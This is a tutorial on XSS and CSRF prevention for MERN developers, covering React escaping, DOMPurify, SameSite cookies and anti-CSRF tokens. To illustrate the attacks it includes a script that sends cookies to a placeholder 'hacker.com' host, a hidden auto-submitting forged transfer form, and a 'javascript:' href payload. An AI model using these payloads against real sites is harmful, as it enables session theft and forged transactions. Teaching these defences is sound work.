# CSRF & XSS

> The two most common web vulnerabilities and how to prevent them in the MERN stack.

## 1. Cross-Site Scripting (XSS)

XSS occurs when an attacker injects malicious JavaScript into your application, which is then executed by other users' browsers.

### The Attack
1. Attacker posts a comment: `<script>fetch('http://hacker.com?cookie=' + document.cookie)</script>`
2. Your server saves the comment to the database.
3. Another user views the comment.
4. The user's browser executes the script, stealing their session cookie.

### Prevention in React (Good News)
React is naturally resistant to XSS. If you try to render the string above, React automatically escapes it (turns `<` into `&lt;`), rendering it as harmless text.

**React XSS Vulnerabilities (How to shoot yourself in the foot):**
1. Using `dangerouslySetInnerHTML`. Avoid this unless absolutely necessary, and *always* sanitize the input first.
2. Rendering user input into an `href` attribute without validation (e.g., `<a href={userInput}>`). The user could input `javascript:alert(1)`.

### Prevention in Node/Express
Sanitize data before saving it to the database, especially if you plan to use `dangerouslySetInnerHTML` later.

```typescript
// Sanitize HTML using DOMPurify (server-side via JSDOM)
import DOMPurify from 'isomorphic-dompurify';

const cleanHtml = DOMPurify.sanitize(dirtyHtml);
```

---

## 2. Cross-Site Request Forgery (CSRF)

CSRF is an attack that forces an authenticated user to execute unwanted actions on a web application in which they are currently authenticated.

### The Attack
1. User logs into their bank (`bank.com`), getting a session cookie.
2. User visits `malicious.com`.
3. `malicious.com` has a hidden form:
   ```html
   <form action="https://bank.com/transfer" method="POST">
     <input type="hidden" name="amount" value="10000">
     <input type="hidden" name="to" value="hacker">
   </form>
   <script>document.forms[0].submit()</script>
   ```
4. The browser automatically attaches the `bank.com` session cookie to the POST request.
5. The bank server processes the transfer because the cookie is valid.

### Prevention

#### 1. SameSite Cookie Attribute (Modern & Easy)
Set the `SameSite` attribute on your session cookies to `Lax` or `Strict`. This tells the browser: "Do not attach this cookie to cross-origin requests." This effectively kills standard CSRF attacks.

```typescript
app.use(session({
  // ...
  cookie: {
    sameSite: 'lax', // or 'strict'
    httpOnly: true,
    secure: true
  }
}));
```

#### 2. Anti-CSRF Tokens (Legacy/Fallback)
If you cannot rely on `SameSite`, the server must generate a unique, cryptographically strong token for the user's session. The frontend must read this token (usually from a meta tag) and include it in a custom header (e.g., `X-CSRF-Token`) on every state-changing request (POST, PUT, DELETE). The server verifies the token matches the session.

*(Note: If you use JWTs sent in the `Authorization` header instead of cookies, you are naturally immune to CSRF because the browser does not automatically attach headers to cross-site requests).*

## Interview Questions

1. **How does React prevent XSS?** — By default, React DOM escapes any values embedded in JSX before rendering them. This ensures that string variables are treated strictly as text, not HTML or executable code.

2. **Why are JWTs immune to CSRF?** — CSRF relies on the browser's automatic behavior of attaching cookies to any request destined for the cookie's domain, regardless of where the request originated. JWTs are stored in memory or local storage and must be manually attached to the `Authorization` header by your JavaScript code. A malicious site cannot read your local storage, nor can it force your browser to attach the header.

3. **What is `dangerouslySetInnerHTML`?** — It is React's replacement for using `innerHTML` in the browser DOM. The name is intentionally frightening to remind developers that inserting raw HTML is dangerous and exposes the application to XSS attacks.

## Checklist

- [ ] React: `dangerouslySetInnerHTML` avoided or heavily audited
- [ ] React: User input validated before being used in `href` or `src` attributes
- [ ] Node: Rich text input sanitized using `DOMPurify` before saving
- [ ] Cookies: `SameSite: 'lax'` or `strict` configured for all authentication cookies
- [ ] Cookies: `httpOnly: true` configured to prevent XSS cookie theft

## References
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)


## Commands & Suggestions

### Installation
```bash
npm install helmet xss-clean
```

### Practical Suggestions
- **XSS Prevention:** React automatically escapes HTML strings, mitigating most XSS attacks. However, NEVER use `dangerouslySetInnerHTML` unless the content has been rigorously sanitized using a library like `DOMPurify`.
- **CSRF Prevention:** If using JWTs stored in `HttpOnly` cookies, you must implement CSRF protection. A common pattern is setting a custom header (e.g., `X-Requested-With: XMLHttpRequest`) on your frontend fetch client, and verifying its existence on the backend.

